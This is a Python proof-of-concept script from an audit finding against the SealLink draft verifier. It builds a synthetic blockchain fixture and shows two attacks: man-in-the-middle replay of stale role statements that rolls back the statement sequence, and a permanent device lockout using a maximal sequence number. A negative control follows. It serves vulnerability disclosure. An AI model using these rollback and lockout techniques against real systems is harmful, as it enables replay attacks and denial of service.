#!/usr/bin/env python3
"""
PoC for H-01 [Class I — HIGH]: statement-head Per-signer_class Monotonicity
Allows MITM Rollback via Stale Unseen role Statements & Permanent 2^53 - 1
Device-Class Lockout on unmodified SealLink v1.0.0-draft.27 (bff37882).

Citations:
  - spec/SPEC-03-identity-and-custody.md §3.1 (L102)
  - spec/SPEC-06-grants-and-delegation.md §6 (L211)
  - tools/seallink_verifier.py FencedJournal.append (L1689-1713) & verify_statement (L18915-18935)
"""

from __future__ import annotations

import seallink_ref as sl
import seallink_verifier as sv

MAX_UINT53 = 9007199254740991
NOW = 1_770_000_000
TIP = 750_000


def _bh(h: int) -> str:
    return sl.sha256(f"h01-blk-{h}".encode("utf-8")).hex()


def _build_fixture(v: sv.Tier1Verifier):
    net, genesis = v.pinned_network, v.pinned_genesis
    blks = {_bh(h): h for h in range(TIP - 3000, TIP + 1)}
    btimes = {str(h): (NOW - 300) - (TIP - h) * 600 for h in range(TIP - 3000, TIP + 1)}

    funder_sk = sl.deterministic_privkey("poc-h01-funder")
    funder_pk33 = sl.compressed_pubkey(funder_sk)
    funder_spk = sl.compile_script_policy({"kind": "key", "pk": funder_pk33})[0].hex()
    fund_txid = sl.sha256(b"poc-h01-fund-tx").hex()

    owner_sk = sl.deterministic_privkey("poc-h01-owner")
    owner_pol = {"kind": "key", "pk": sl.compressed_pubkey(owner_sk)}
    owner_spk = sl.compile_script_policy(owner_pol)[0].hex()
    grant_sk = sl.deterministic_privkey("poc-h01-grant")
    grant_pk = sl.xonly_pubkey(grant_sk)
    dev1_sk = sl.deterministic_privkey("poc-h01-dev1")
    dev1_pk = sl.xonly_pubkey(dev1_sk)
    dev2_sk = sl.deterministic_privkey("poc-h01-dev2")
    dev2_pk = sl.xonly_pubkey(dev2_sk)

    reg = {"txid": sl.sha256(b"poc-h01-reg").hex(), "vout": 0}
    iss_pin = {"name": "id/alice", "registration": reg, "owner_policy": owner_pol}

    seal1_txid = sl.sha256(b"poc-h01-seal1").hex()
    seal2_txid = sl.sha256(b"poc-h01-seal2").hex()
    seal1 = {"txid": seal1_txid, "vout": 0, "script_policy": owner_pol}
    seal2 = {"txid": seal2_txid, "vout": 0, "script_policy": owner_pol}

    dev1_entry = {
        "type": "seallink-device-entry/1",
        "network": net,
        "owner": "id/alice",
        "label": "laptop-1",
        "key": dev1_pk,
        "ceiling": 2,
        "presence": "declared",
        "seal": seal1,
        "salt": sl.sha256(b"poc-h01-salt1").hex(),
    }
    dev2_entry = {
        "type": "seallink-device-entry/1",
        "network": net,
        "owner": "id/alice",
        "label": "laptop-2-clean",
        "key": dev2_pk,
        "ceiling": 2,
        "presence": "declared",
        "seal": seal2,
        "salt": sl.sha256(b"poc-h01-salt2").hex(),
    }
    dev_root, dev_proofs = sl.build_salted_set_merkle(
        [dev1_entry, dev2_entry], depth=16, mask_seed=sl.sha256(b"poc-h01-mask")
    )
    dev_head = {
        "type": "seallink-set-head/1",
        "network": net,
        "owner": "id/alice",
        "set_kind": "devices",
        "seq": 1,
        "merkle_root": dev_root,
    }
    man = {
        "type": "seallink-manifest/1",
        "network": net,
        "owner": "id/alice",
        "seq": 1,
        "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(dev_head)}},
    }
    man_sha = sl.content_addr(man)
    nrec = sv.make_name_history(
        "id/alice",
        reg,
        owner_pol,
        {"link": {"grant": grant_pk}, "m": {"h": man_sha, "s": 1}},
        first_height=748000,
        update_height=749000,
    )
    for u in nrec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = btimes[str(uh)]

    txs = {
        fund_txid: {
            "block_hash": _bh(TIP - 2999),
            "block_time": btimes[str(TIP - 2999)],
            "confirmed_height": TIP - 2999,
            "outputs": {"0": {"script_pubkey_hex": funder_spk, "value_sat": 1_000_000}},
        },
    }
    utxos = {}
    for stx in (seal1_txid, seal2_txid):
        txs[stx] = {
            "block_hash": _bh(749000),
            "block_time": btimes["749000"],
            "confirmed_height": 749000,
            "inputs": [
                sv.make_segwit_input(
                    fund_txid, 0, sighash=0x01, witness_extra=[funder_pk33], prevout_script_pubkey_hex=funder_spk
                )
            ],
            "outputs": {"0": {"script_pubkey_hex": owner_spk, "value_sat": 10_000}},
        }
        utxos[f"{stx}:0"] = {
            "txid": stx,
            "vout": 0,
            "confirmed_height": 749000,
            "block_hash": _bh(749000),
            "spent": False,
            "script_pubkey_hex": owner_spk,
            "value_sat": 10_000,
        }

    chain = sv.ChainView(
        {
            "network": net,
            "genesis": genesis,
            "tip_height": TIP,
            "tip_hash": _bh(TIP),
            "tip_header_time": NOW - 60,
            "tip_first_sight": NOW - 30,
            "now": NOW,
            "clock_watermark": NOW - 100,
            "tip_median_time_past": NOW - 300,
            "credible_utc_interval": [NOW - 10, NOW + 10],
            "best_header_height": TIP,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": TIP, "hash": _bh(TIP)},
                "end": {"height": TIP, "hash": _bh(TIP)},
            },
            "comparison_peers": [
                {"id": "p1", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
                {"id": "p2", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
            ],
            "blocks": blks,
            "block_times": btimes,
            "names": {"id/alice": nrec},
            "txs": txs,
            "utxos": utxos,
            "manifests": {man_sha: man},
        }
    )

    dev1_proof = {"head": dev_head, "entry": dev1_entry, "proof": dev_proofs[sl.signing_digest(dev1_entry).hex()]}
    dev2_proof = {"head": dev_head, "entry": dev2_entry, "proof": dev_proofs[sl.signing_digest(dev2_entry).hex()]}

    def make_stmt(seq: int, tag: bytes, sk: bytes, pk: str) -> dict:
        p = {
            "type": "seallink-statement/1",
            "network": net,
            "genesis": genesis,
            "issuer": iss_pin,
            "statement_kind": "config-section",
            "subject": {"host_id": "host1", "section": "policy"},
            "seq": seq,
            "not_before": NOW - 3600,
            "not_after": NOW + 3600,
            "body_sha256": sl.sha256(tag).hex(),
        }
        return {
            "payload": p,
            "signatures": {
                "policy": {"m": 1, "pks": [pk]},
                "sigs": [{"pk": pk, "sig": sl.schnorr_sign(sl.signing_digest(p), sk)}],
            },
        }

    return chain, iss_pin, man, (grant_sk, grant_pk), (dev1_sk, dev1_pk, dev1_proof), (dev2_sk, dev2_pk, dev2_proof), make_stmt


def main() -> None:
    assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"
    v = sv.Tier1Verifier(require_jsonschema=True)
    chain, iss_pin, man, (grant_sk, grant_pk), (dev1_sk, dev1_pk, dev1_proof), (dev2_sk, dev2_pk, dev2_proof), make_stmt = _build_fixture(v)

    # --- Positive Exploit 1a: MITM rollback via stale unseen role seq=1 after device seq=5 ---
    j1a = sv.FencedJournal("11" * 32, chain_scope=(v.pinned_network, v.pinned_genesis))
    r_d5 = v.verify_statement(
        make_stmt(5, b"fresh-dev-seq5", dev1_sk, dev1_pk),
        chain,
        device_proof=dev1_proof,
        owner_manifest=man,
        journal=j1a,
        trust_root_pin=iss_pin,
        local_host_id="host1",
    )
    assert r_d5.verdict == "ADMIT", f"Setup failed: {r_d5}"
    r_r1 = v.verify_statement(
        make_stmt(1, b"stale-unseen-role-seq1", grant_sk, grant_pk),
        chain,
        journal=j1a,
        trust_root_pin=iss_pin,
        local_host_id="host1",
    )
    assert r_r1.verdict == "ADMIT", f"Expected stale unseen role seq=1 rollback ADMIT, got {r_r1}"
    latest_1a = next(iter(j1a.statement_head_latest.values()))
    assert latest_1a["seq"] == 1 and latest_1a["signer_class"] == "role"
    print("PASS [positive-1a]: MITM replayed stale unseen role seq=1 after device seq=5 -> ADMIT (head rolled back 5 -> 1)")

    # --- Positive Exploit 1b: MITM rollback via stale role seq=2 > prev_role(1) after device seq=5 ---
    j1b = sv.FencedJournal("12" * 32, chain_scope=(v.pinned_network, v.pinned_genesis))
    assert v.verify_statement(make_stmt(1, b"role-seq1", grant_sk, grant_pk), chain, journal=j1b, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    assert v.verify_statement(make_stmt(5, b"dev-seq5", dev1_sk, dev1_pk), chain, device_proof=dev1_proof, owner_manifest=man, journal=j1b, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    r_r2 = v.verify_statement(make_stmt(2, b"stale-role-seq2", grant_sk, grant_pk), chain, journal=j1b, trust_root_pin=iss_pin, local_host_id="host1")
    assert r_r2.verdict == "ADMIT", f"Expected stale role seq=2 rollback ADMIT, got {r_r2}"
    latest_1b = next(iter(j1b.statement_head_latest.values()))
    assert latest_1b["seq"] == 2 and latest_1b["signer_class"] == "role"
    print("PASS [positive-1b]: MITM replayed stale role seq=2 (> prev_role=1) after device seq=5 -> ADMIT (head rolled back 5 -> 2)")

    # --- Positive Exploit 2: Permanent device-class lockout via seq = 2^53 - 1 ---
    j2 = sv.FencedJournal("13" * 32, chain_scope=(v.pinned_network, v.pinned_genesis))
    assert v.verify_statement(make_stmt(MAX_UINT53, b"compromised-dev1-max", dev1_sk, dev1_pk), chain, device_proof=dev1_proof, owner_manifest=man, journal=j2, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    assert v.verify_statement(make_stmt(2, b"owner-recovery-role-seq2", grant_sk, grant_pk), chain, journal=j2, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    r_clean_3 = v.verify_statement(make_stmt(3, b"clean-dev2-seq3", dev2_sk, dev2_pk), chain, device_proof=dev2_proof, owner_manifest=man, journal=j2, trust_root_pin=iss_pin, local_host_id="host1")
    r_clean_max = v.verify_statement(make_stmt(MAX_UINT53, b"clean-dev2-max", dev2_sk, dev2_pk), chain, device_proof=dev2_proof, owner_manifest=man, journal=j2, trust_root_pin=iss_pin, local_host_id="host1")
    assert r_clean_3.verdict == "REFUSE" and r_clean_3.refusal_code == "MANIFEST_ROLLBACK"
    assert r_clean_max.verdict == "REFUSE" and r_clean_max.refusal_code == "MANIFEST_ROLLBACK"
    print("PASS [positive-2]: Compromised dev1 seq=2^53-1 permanently bricks clean dev2 after role seq=2 recovery (MANIFEST_ROLLBACK at seq=3 and seq=2^53-1)")

    # --- Negative Control: Replaying already-seen role seq=1 after device seq=5 is refused ---
    j_ctrl = sv.FencedJournal("14" * 32, chain_scope=(v.pinned_network, v.pinned_genesis))
    assert v.verify_statement(make_stmt(1, b"role-seq1", grant_sk, grant_pk), chain, journal=j_ctrl, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    assert v.verify_statement(make_stmt(5, b"dev-seq5", dev1_sk, dev1_pk), chain, device_proof=dev1_proof, owner_manifest=man, journal=j_ctrl, trust_root_pin=iss_pin, local_host_id="host1").verdict == "ADMIT"
    r_replay = v.verify_statement(make_stmt(1, b"role-seq1", grant_sk, grant_pk), chain, journal=j_ctrl, trust_root_pin=iss_pin, local_host_id="host1")
    assert r_replay.verdict == "REFUSE" and r_replay.refusal_code == "MANIFEST_ROLLBACK"
    print("PASS [negative-control]: Replaying already-observed role seq=1 after device seq=5 is refused (MANIFEST_ROLLBACK)")


if __name__ == "__main__":
    main()
